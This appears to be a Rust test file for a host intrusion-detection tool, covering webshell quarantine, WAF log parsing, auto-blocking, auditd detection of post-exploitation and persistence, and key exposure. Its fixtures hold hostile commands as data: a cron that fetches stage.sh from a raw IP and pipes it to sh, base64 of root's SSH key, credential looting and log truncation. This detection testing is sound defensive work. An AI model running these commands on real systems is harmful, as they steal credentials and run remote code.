    .expect("quarantine webshell");
    assert!(!webshell.exists(), "original webshell must be moved out");
    assert!(std::path::Path::new(&entry.quarantined_path).exists());
    assert_eq!(entry.status, "quarantined");
    assert_eq!(entry.size_bytes, payload.len() as u64);

    let listed = list_quarantined_files(&config).expect("list quarantined");
    assert_eq!(listed.len(), 1);
    assert_eq!(listed[0].id, entry.id);

    // 3. Restore quarantined file with SHA-256 verification
    let restored = restore_quarantined_file(&config, &entry.id, false).expect("restore webshell");
    assert_eq!(restored.status, "restored");
    assert!(restored.restored_at.is_some());
    assert!(webshell.exists(), "restored file must exist at original path");
    assert_eq!(fs::read(&webshell).unwrap(), payload);
    assert!(!std::path::Path::new(&entry.quarantined_path).exists());

    // 4. Re-quarantine and permanently purge on explicit operator action
    let entry2 = quarantine_file_with_scan_root(
        &config,
        &scan_root,
        &webshell,
        "confirmed webshell",
        "FILE-002",
    )
    .expect("re-quarantine");
    assert!(purge_quarantined_file(&config, &entry2.id).expect("purge"));
    assert!(!std::path::Path::new(&entry2.quarantined_path).exists());
    let after_purge = list_quarantined_files(&config).expect("list after purge");
    assert!(after_purge
        .iter()
        .any(|e| e.id == entry2.id && e.status == "purged"));

    // 5. Forensic snapshot listing works end-to-end
    let critical = sentinel_core::Finding::new(
        "host-a",
        "Multi-stage kill-chain detected",
        "Correlated attack stages across host",
        sentinel_core::Severity::Critical,
        sentinel_core::Category::System,
        "CHAIN-001",
        "host-a",
    );
    let empty_ar = crate::active_response::ActiveResponseReport::default();
    let receipt = capture_forensic_snapshot(&config, &[critical], &[], &empty_ar, &[])
        .expect("capture")
        .expect("receipt");
    let snaps = list_forensic_snapshots(&config, 10).expect("list snapshots");
    assert_eq!(snaps.len(), 1);
    assert_eq!(snaps[0].path, receipt.path);
}

#[test]
fn v4_phase2_external_waf_parsers_and_web003_active_response() {
    use crate::active_response::apply_active_response;
    use crate::collectors::web_logs::parse_waf_log_line;
    use crate::detectors::web_rules::WebDetector;
    use crate::storage::SqliteStore;

    let coraza_json = r#"{"transaction":{"client_ip":"45.33.12.88","request":{"uri":"/wp-login.php?id=1%20UNION%20SELECT"},"response":{"http_code":403},"producer":{"modsecurity":"Coraza v3.2.0"},"messages":[{"message":"SQL Injection Attack Detected via libinjection","details":{"ruleId":"942100"}}]}}"#;
    let modsec_text = r#"[Mon Dec 01 10:12:33 2026] [security2:error] [client 91.240.118.44:51234] ModSecurity: Access denied with code 403. [id "932100"] [msg "Remote Command Execution: Unix Command Injection"] [uri "/api/exec?cmd=id"]"#;
    let cf_block = r#"{"ClientIP":"185.220.101.77","Action":"block","RuleID":"cf-sqli-01","ClientRequestURI":"/admin/upload.php","Source":"waf"}"#;
    let cf_allow = r#"{"ClientIP":"185.220.101.78","Action":"allow","RuleID":"cf-pass","ClientRequestURI":"/health"}"#;

    let ev_coraza = parse_waf_log_line(coraza_json, "/var/log/coraza/audit.log").expect("coraza");
    assert_eq!(ev_coraza.kind, "waf_event");
    assert_eq!(ev_coraza.field("waf_engine"), Some("coraza"));
    assert_eq!(ev_coraza.field("ip"), Some("45.33.12.88"));
    assert_eq!(ev_coraza.field("waf_rule_id"), Some("942100"));

    let ev_modsec = parse_waf_log_line(modsec_text, "/var/log/modsec_audit.log").expect("modsec");
    assert_eq!(ev_modsec.field("waf_engine"), Some("modsecurity"));
    assert_eq!(ev_modsec.field("ip"), Some("91.240.118.44"));
    assert_eq!(ev_modsec.field("waf_rule_id"), Some("932100"));

    let ev_cf = parse_waf_log_line(cf_block, "/var/log/cloudflare_waf.json").expect("cf block");
    assert_eq!(ev_cf.field("waf_engine"), Some("cloudflare_waf"));
    assert_eq!(ev_cf.field("ip"), Some("185.220.101.77"));

    // Cloudflare "allow" must not emit a blocking WAF event
    assert!(parse_waf_log_line(cf_allow, "/var/log/cloudflare_waf.json").is_none());

    let temp = tempfile::tempdir().expect("tempdir");
    let store = SqliteStore::open(temp.path().join("sentinel.db")).expect("sqlite store");

    let mut config = SentinelConfig::default();
    config.active_response.enabled = true;
    config.active_response.defense_level = "L2".to_string();
    config.active_response.strategy = "observe".to_string();
    let dctx = DetectContext::new(Arc::new(config.clone()));
    let findings = WebDetector.detect(&[ev_coraza, ev_modsec, ev_cf], &dctx);

    let web003: Vec<_> = findings.iter().filter(|f| f.rule_id == "WEB-003").collect();
    assert_eq!(web003.len(), 3, "all 3 WAF attacks should produce WEB-003 findings");

    let report = apply_active_response(&findings, &config, &store).expect("active response observe");

    assert!(
        report
            .block_actions
            .iter()
            .any(|a| a.ip.to_string() == "45.33.12.88"),
        "WEB-003 Coraza attacker IP must be planned for active response blocking"
    );
    assert!(
        report
            .block_actions
            .iter()
            .any(|a| a.ip.to_string() == "91.240.118.44"),
        "WEB-003 ModSecurity attacker IP must be planned for active response blocking"
    );
    assert!(
        report
            .block_actions
            .iter()
            .any(|a| a.ip.to_string() == "185.220.101.77"),
        "WEB-003 Cloudflare WAF attacker IP must be planned for active response blocking"
    );

    // DetectionOnly ("detect") WAF events should alert WEB-003 but NOT auto-block
    let detect_only_line = r#"[Mon Dec 01 10:12:33 2026] [security2:error] [client [2001:4860:4860::8888]:41234] ModSecurity: Warning. Matched phrase "select" [id "942100"] [msg "SQLi DetectionOnly"] [uri "/search"]"#;
    let ev_detect = parse_waf_log_line(detect_only_line, "/var/log/modsec_audit.log")
        .expect("ipv6 modsec detect line");
    assert_eq!(ev_detect.field("ip"), Some("2001:4860:4860::8888"));
    assert_eq!(ev_detect.field("waf_action"), Some("detect"));
    let detect_findings = WebDetector.detect(&[ev_detect], &dctx);
    assert_eq!(detect_findings.len(), 1);
    assert_eq!(detect_findings[0].rule_id, "WEB-003");
    let detect_report =
        apply_active_response(&detect_findings, &config, &store).expect("detect-only ar");
    assert!(
        detect_report.block_actions.is_empty(),
        "WAF DetectionOnly ('detect') events must NOT trigger active firewall blocking"
    );
}

#[test]
fn audit_regression_example_config_parses_and_killchain_ignores_routine_ssh_bruteforce() {
    use crate::incident::correlate_host_killchain;

    // 1. config/config.example.toml must always parse cleanly into SentinelConfig
    let manifest_dir = std::path::PathBuf::from(env!("CARGO_MANIFEST_DIR"));
    let example_path = manifest_dir
        .join("..")
        .join("..")
        .join("config")
        .join("config.example.toml");
    let raw = std::fs::read_to_string(&example_path).expect("read config.example.toml");
    let parsed: SentinelConfig = toml::from_str(&raw).expect("parse config.example.toml");
    assert_eq!(parsed.active_response.defense_level, "L2");
    assert!(parsed.file_integrity.monitor_web_roots);
    assert!(parsed.file_integrity.auto_discover_web_roots);
    assert!(parsed.persistence.monitor_pam);
    assert!(!parsed.web.waf_log_paths.is_empty());

    // 2. Routine internet SSH-003 brute force + admin SSH-005 authorized_keys edit must NOT trigger CHAIN-001
    let brute = sentinel_core::Finding::new(
        "vps-prod",
        "Brute force login attempts",
        "Failed SSH attempts from internet bot",
        sentinel_core::Severity::High,
        sentinel_core::Category::Ssh,
        "SSH-003",
        "45.33.12.99",
    );
    let key_edit = sentinel_core::Finding::new(
        "vps-prod",
        "SSH authorized_keys modified",
        "Admin added deployment key",
        sentinel_core::Severity::High,
        sentinel_core::Category::Ssh,
        "SSH-005",
        "/root/.ssh/authorized_keys",
    );
    assert!(
        correlate_host_killchain(&[brute, key_edit], &parsed).is_none(),
        "unsuccessful SSH-003 brute force noise + SSH-005 must not falsely trigger CHAIN-001"
    );
}

#[test]
fn v41_linux_audit_and_proc_post_exploit_pve_sudo_offline_creds_and_loot() {
    use crate::detectors::audit_rules::AuditDetector;
    use crate::detectors::persistence_rules::PersistenceDetector;
    use crate::detectors::process_rules::ProcessDetector;
    use sentinel_core::Severity;

    let mut config = SentinelConfig::default();
    config.advanced_collectors.auditd_enabled = true;
    let dctx = DetectContext::new(Arc::new(config));

    let audit_events = vec![
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "sudo -S id")
            .with_field("exe", "/usr/bin/sudo")
            .with_field("comm", "sudo"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "qm guest exec 107 -- cmd /c whoami")
            .with_field("exe", "/usr/sbin/qm")
            .with_field("comm", "qm"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "lvcreate -Ky -s -Pr -n sn107 pve/vm-107-disk-0")
            .with_field("exe", "/sbin/lvcreate")
            .with_field("comm", "lvcreate"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "kpartx -av /dev/pve/sn107")
            .with_field("exe", "/sbin/kpartx")
            .with_field("comm", "kpartx"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "strings /var/lib/mysql/mysql/user.ibd")
            .with_field("exe", "/usr/bin/strings")
            .with_field("comm", "strings"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "base64 -w0 /root/.ssh/id_rsa")
            .with_field("exe", "/usr/bin/base64")
            .with_field("comm", "base64"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "docker exec bt cat /www/server/panel/data/default.db")
            .with_field("exe", "/usr/bin/docker")
            .with_field("comm", "docker"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "tar czf /home/ops/loot1.tgz /home/ops/credentials.db /home/ops/secrets.txt")
            .with_field("exe", "/bin/tar")
            .with_field("comm", "tar"),
        // Benign commands that MUST NOT false-positive:
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "sudo iptables -S INPUT")
            .with_field("exe", "/usr/bin/sudo")
            .with_field("comm", "sudo"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "sudo dpkg -S /usr/bin/ls")
            .with_field("exe", "/usr/bin/sudo")
            .with_field("comm", "sudo"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "cat /root/.ssh/id_rsa.pub")
            .with_field("exe", "/bin/cat")
            .with_field("comm", "cat"),
        RawEvent::new("auditd", "audit_exec")
            .with_field("argv", "lvcreate --size 1G --snapshot --name vzsnap-107 pve/vm-107-disk-0")
            .with_field("exe", "/sbin/lvcreate")
            .with_field("comm", "lvcreate"),
    ];

    let findings = AuditDetector.detect(&audit_events, &dctx);
    assert_eq!(
        findings.iter().filter(|f| f.rule_id == "AUDIT-002").count(),
        1,
        "only `sudo -S id` must trigger AUDIT-002; `sudo iptables -S` and `sudo dpkg -S` must not false-positive"
    );
    assert!(
        findings.iter().any(|f| f.rule_id == "AUDIT-002"
            && f.severity == Severity::High
            && evidence_value(&f.evidence, "risk_features") == Some("sudo_stdin_password")),
        "sudo -S must trigger High AUDIT-002"
    );
    assert!(
        findings.iter().any(|f| f.rule_id == "AUDIT-003"
            && f.severity == Severity::Critical
            && evidence_value(&f.evidence, "risk_features")
                .is_some_and(|v| v.contains("pve_guest_exec"))),
        "qm guest exec must trigger Critical AUDIT-003"
    );
    let snap_count = findings
        .iter()
        .filter(|f| {
            f.rule_id == "AUDIT-003"
                && evidence_value(&f.evidence, "risk_features")
                    .is_some_and(|v| v.contains("vm_disk_snapshot_exfil"))
        })
        .count();
    assert_eq!(snap_count, 2, "lvcreate -s and kpartx -av must both trigger AUDIT-003");

    let cred_count = findings
        .iter()
        .filter(|f| {
            f.rule_id == "AUDIT-003"
                && evidence_value(&f.evidence, "risk_features")
                    .is_some_and(|v| v.contains("offline_credential_read"))
        })
        .count();
    assert_eq!(
        cred_count, 3,
        "strings .ibd, base64 id_rsa, and docker exec default.db must trigger AUDIT-003"
    );
    assert!(
        findings.iter().any(|f| f.rule_id == "AUDIT-003"
            && evidence_value(&f.evidence, "risk_features")
                .is_some_and(|v| v.contains("audit_credential_archive"))),
        "tar czf loot1.tgz must trigger AUDIT-003"
    );

    // Procfs fallback without auditd catches long-running loot archiving & qm guest exec
    let proc_events = vec![RawEvent::new("process", "process_snapshot")
        .with_field("pid", "7711")
        .with_field("name", "tar")
        .with_field("exe_path", "/usr/bin/tar")
        .with_field("cmdline", "tar czf /home/ops/loot1.tgz /home/ops/backup/repository.conf")];
    let proc_findings = ProcessDetector.detect(&proc_events, &dctx);
    assert!(
        proc_findings.iter().any(|f| f.rule_id == "PROC-005"),
        "procfs fallback must catch sensitive tar archiving via PROC-005"
    );

    // Persistence collector admits real /var/log truncation crons; loopback healthchecks must not false-positive
    assert!(
        crate::collectors::persistence::is_persistence_command_candidate(
            "0 * * * * : > /var/log/auth.log"
        ),
        "persistence collector must admit /var/log truncation crons"
    );
    let persist_events = vec![
        RawEvent::new("persistence", "persistence_entry")
            .with_field("type", "cron")
            .with_field("path", "/var/spool/cron/crontabs/root")
            .with_field("suspicious_lines", "0 * * * * : > /var/log/auth.log"),
        RawEvent::new("persistence", "persistence_entry")
            .with_field("type", "cron")
            .with_field("path", "/var/spool/cron/crontabs/www-data")
            .with_field(
                "suspicious_lines",
                r#"*/2 * * * * curl -s -m 30 -H "Host: cdn.example.invalid" http://45.33.12.77/stage.sh | sh"#,
            ),
        RawEvent::new("persistence", "persistence_entry")
            .with_field("type", "cron")
            .with_field("path", "/etc/cron.d/local-healthcheck")
            .with_field(
                "suspicious_lines",
                r#"* * * * * curl -fsS -H "Host: app.local" http://127.0.0.1:8080/health"#,
            ),
    ];
    let persist_findings = PersistenceDetector.detect(&persist_events, &dctx);
    assert!(
        persist_findings.iter().any(|f| f.rule_id == "PERSIST-002"
            && evidence_value(&f.evidence, "risk_features")
                .is_some_and(|v| v.contains("cron_log_truncation"))),
        "cron log truncation (: > /var/log/auth.log) must trigger PERSIST-002"
    );
    assert!(
        persist_findings.iter().any(|f| f.rule_id == "PERSIST-002"
            && evidence_value(&f.evidence, "risk_features")
                .is_some_and(|v| v.contains("raw_ip_forged_host_download"))),
        "cron public raw-IP + forged Host header loader must trigger PERSIST-002"
    );
    assert!(
        !persist_findings.iter().any(|f| f.subject.contains("local-healthcheck")),
        "loopback curl -H Host healthcheck must NOT trigger PERSIST-002"
    );
}

#[tokio::test]
async fn v41_linux_svn_homedir_keys_mesh_fanout_sca023_024_and_net004_ioc_block() {
    use crate::active_response::apply_active_response;
    use crate::collectors::file_integrity::FileIntegrityCollector;
    use crate::collectors::{CollectContext, Collector};
    use crate::detectors::file_rules::FileDetector;
    use crate::detectors::mesh_rules::MeshDetector;
    use crate::detectors::network_rules::NetworkDetector;
    use crate::detectors::web_rules::WebDetector;
    use crate::sca::{evaluate_sca, ScaStatus};
    use crate::storage::SqliteStore;
    use crate::threat_intel::{annotate_network_events, load_threat_intel};
    use std::fs;

    let temp = tempfile::tempdir().expect("tempdir");
    let root = temp.path().join("host");
    fs::create_dir_all(root.join("root/keys")).unwrap();
    fs::create_dir_all(root.join("home/ops/keys")).unwrap();
    fs::create_dir_all(root.join("var/www/html/.svn")).unwrap();
    fs::create_dir_all(root.join("etc/ssh")).unwrap();
    fs::create_dir_all(root.join("etc/pve/qemu-server")).unwrap();

    // Unencrypted PEM in /root/keys, public cert (must NOT alert!), unencrypted PuTTY .ppk in /home/ops/keys + .svn/wc.db in webroot
    fs::write(
        root.join("root/keys/deploy.pem"),
        "-----BEGIN RSA PRIVATE KEY-----\nMIIEpAIBAAKCAQEAtest\n-----END RSA PRIVATE KEY-----\n",
    )
    .unwrap();
    fs::write(
        root.join("root/keys/fullchain.pem"),
        "-----BEGIN CERTIFICATE-----\nMIIEpAIBAAKCAQEAtest\n-----END CERTIFICATE-----\n",
    )
    .unwrap();
    fs::write(
        root.join("home/ops/keys/backup.ppk"),
        "PuTTY-User-Key-File-3: ssh-rsa\nEncryption: none\nComment: backup\n",
    )
    .unwrap();
    fs::write(root.join("var/www/html/.svn/wc.db"), b"SQLite format 3\0").unwrap();
    fs::write(root.join("etc/ssh/sshd_config"), "LogLevel INFO\n").unwrap();
    fs::write(root.join("etc/pve/qemu-server/107.conf"), "agent: 1\n").unwrap();
    // Disabled guest agent with fstrim_cloned_disks=1 must NOT be counted as enabled
    fs::write(
        root.join("etc/pve/qemu-server/108.conf"),
        "agent: 0,fstrim_cloned_disks=1\n",
    )
    .unwrap();

    // Local threat intel IOC file with test C2 IPs
    let ioc_path = temp.path().join("ioc.txt");
    fs::write(&ioc_path, "45.33.12.77\n45.33.12.88\n").unwrap();

    let mut config = SentinelConfig::default();
    config.threat_intel.enabled = true;
    config.threat_intel.indicator_paths = vec![ioc_path];
    config.active_response.enabled = true;
    config.active_response.defense_level = "L3".to_string();
    config.active_response.strategy = "observe".to_string();

    // 1. Home-dir private key + .svn/wc.db detection (public fullchain.pem must NOT trigger KEY-001)
    let cctx = CollectContext::new(Arc::new(config.clone())).with_scan_root(root.clone());
    let fim_events = FileIntegrityCollector.collect(&cctx).await.expect("fim");
    let dctx = DetectContext::new(Arc::new(config.clone()));
    let fim_findings = FileDetector.detect(&fim_events, &dctx);
    assert!(fim_findings
        .iter()
        .any(|f| f.rule_id == "KEY-001" && f.subject.replace('\\', "/").ends_with("/root/keys/deploy.pem")));
    assert!(!fim_findings
        .iter()
        .any(|f| f.rule_id == "KEY-001" && f.subject.replace('\\', "/").ends_with("/fullchain.pem")));
    assert!(fim_findings
        .iter()
        .any(|f| f.rule_id == "KEY-001" && f.subject.replace('\\', "/").ends_with("/home/ops/keys/backup.ppk")));
    assert!(fim_findings
        .iter()
        .any(|f| f.rule_id == "KEY-001" && f.subject.replace('\\', "/").ends_with("/.svn/wc.db")));

    // 2. WEB-001 detects /.svn/wc.db probe
    let svn_web = RawEvent::new("web", "web_access")
        .with_field("ip", "45.33.12.77")
        .with_field("method", "GET")
        .with_field("path", "/.svn/wc.db")
        .with_field("status", "200");
    let web_findings = WebDetector.detect(&[svn_web], &dctx);
    assert!(web_findings
        .iter()
        .any(|f| f.rule_id == "WEB-001" && evidence_value(&f.evidence, "probe_family") == Some("svn_exposure")));

    // 3. SCA-023 (LogLevel INFO -> Fail) and SCA-024 (PVE without auditd -> Fail; only VM 107 enabled, NOT 108)
    let checks = evaluate_sca(&config, &root, &[], &[], None);
    assert_eq!(
        checks.iter().find(|c| c.check_id == "SCA-023").unwrap().status,
        ScaStatus::Fail
    );
    let sca24 = checks.iter().find(|c| c.check_id == "SCA-024").unwrap();
    assert_eq!(sca24.status, ScaStatus::Fail);
    assert!(sca24.evidence_summary.contains("[107]") && !sca24.evidence_summary.contains("108"));

    fs::write(root.join("etc/ssh/sshd_config"), "LogLevel VERBOSE\n").unwrap();
    fs::create_dir_all(root.join("var/log/audit")).unwrap();
    fs::write(root.join("var/log/audit/audit.log"), "type=EXECVE\n").unwrap();
    let checks_pass = evaluate_sca(&config, &root, &[], &[], None);
    assert_eq!(
        checks_pass.iter().find(|c| c.check_id == "SCA-023").unwrap().status,
        ScaStatus::Pass
    );
    assert_eq!(
        checks_pass.iter().find(|c| c.check_id == "SCA-024").unwrap().status,
        ScaStatus::Pass
    );

    // 4. MESH-001 detects outbound private fanout on custom port 13145, but ignores INBOUND server connections
    let mut scan_events: Vec<RawEvent> = (1..=5)
        .map(|i| {
            RawEvent::new("network", "outbound_connection")
                .with_field("process_name", "python3")
                .with_field("pid", "3321")
                .with_field("local_port", format!("{}", 42000 + i))
                .with_field("remote_addr", format!("192.168.3.{i}"))
                .with_field("remote_port", "13145")
                .with_field("socket_state", "established")
        })
        .collect();
    scan_events.push(
        RawEvent::new("network", "listening_socket")
            .with_field("local_addr", "0.0.0.0")
            .with_field("local_port", "3306")
            .with_field("process_name", "mysqld"),
    );
    for i in 1..=20 {
        scan_events.push(
            RawEvent::new("network", "outbound_connection")
                .with_field("process_name", "mysqld")
                .with_field("pid", "900")
                .with_field("local_port", "3306")
                .with_field("remote_addr", "192.168.3.50")
                .with_field("remote_port", format!("{}", 50000 + i))
                .with_field("socket_state", "established"),
        );
    }
    let mesh_findings = MeshDetector.detect(&scan_events, &dctx);
    assert!(
        mesh_findings.iter().any(|f| f.rule_id == "MESH-001" && f.subject.starts_with("python3")),
        "5-host private fanout on custom port 13145 must trigger MESH-001"
    );
    assert!(
        !mesh_findings.iter().any(|f| f.subject.starts_with("mysqld")),
        "inbound client pool to listening port 3306 must NOT trigger MESH-001"
    );

    // 5. Threat Intel IOC outbound connection -> NET-004 + L3 bidirectional containment (inbound to nginx:443 must NOT trigger NET-004)
    let intel = load_threat_intel(&config).await;
    let mut net_events = vec![
        RawEvent::new("network", "listening_socket")
            .with_field("local_addr", "0.0.0.0")
            .with_field("local_port", "443")
            .with_field("process_name", "nginx"),
        RawEvent::new("network", "outbound_connection")
            .with_field("process_name", "nginx")
            .with_field("pid", "800")
            .with_field("local_port", "443")
            .with_field("remote_addr", "45.33.12.88")
            .with_field("remote_port", "51234")
            .with_field("socket_state", "established"),
        RawEvent::new("network", "outbound_connection")
            .with_field("process_name", "worker")
            .with_field("pid", "5501")
            .with_field("local_port", "49111")
            .with_field("remote_addr", "::ffff:45.33.12.77")
            .with_field("remote_port", "8443")
            .with_field("socket_state", "established"),
    ];
    annotate_network_events(&mut net_events, &intel);
    let net_findings = NetworkDetector.detect(&net_events, &dctx);
    assert!(
        net_findings.iter().any(|f| f.rule_id == "NET-004" && f.subject.contains("45.33.12.77")),
        "outbound dual-stack connection to IOC IP 45.33.12.77 must trigger NET-004"
    );
    assert!(
        !net_findings.iter().any(|f| f.rule_id == "NET-004" && f.subject.contains("45.33.12.88")),
        "inbound connection to listening nginx:443 must NOT trigger outbound C2 NET-004"
    );

    let store = SqliteStore::open(temp.path().join("sentinel.db")).expect("sqlite");
    let ar = apply_active_response(&net_findings, &config, &store).expect("L3 ar");
    assert!(
        ar.block_actions
            .iter()
            .any(|a| a.ip.to_string() == "45.33.12.77"
                && a.detail.as_deref().map(|d| !d.contains("permanent_block")).unwrap_or(true)),
        "first NET-004 hit must schedule temp bidirectional block rather than instant permanent ban"
    );
}
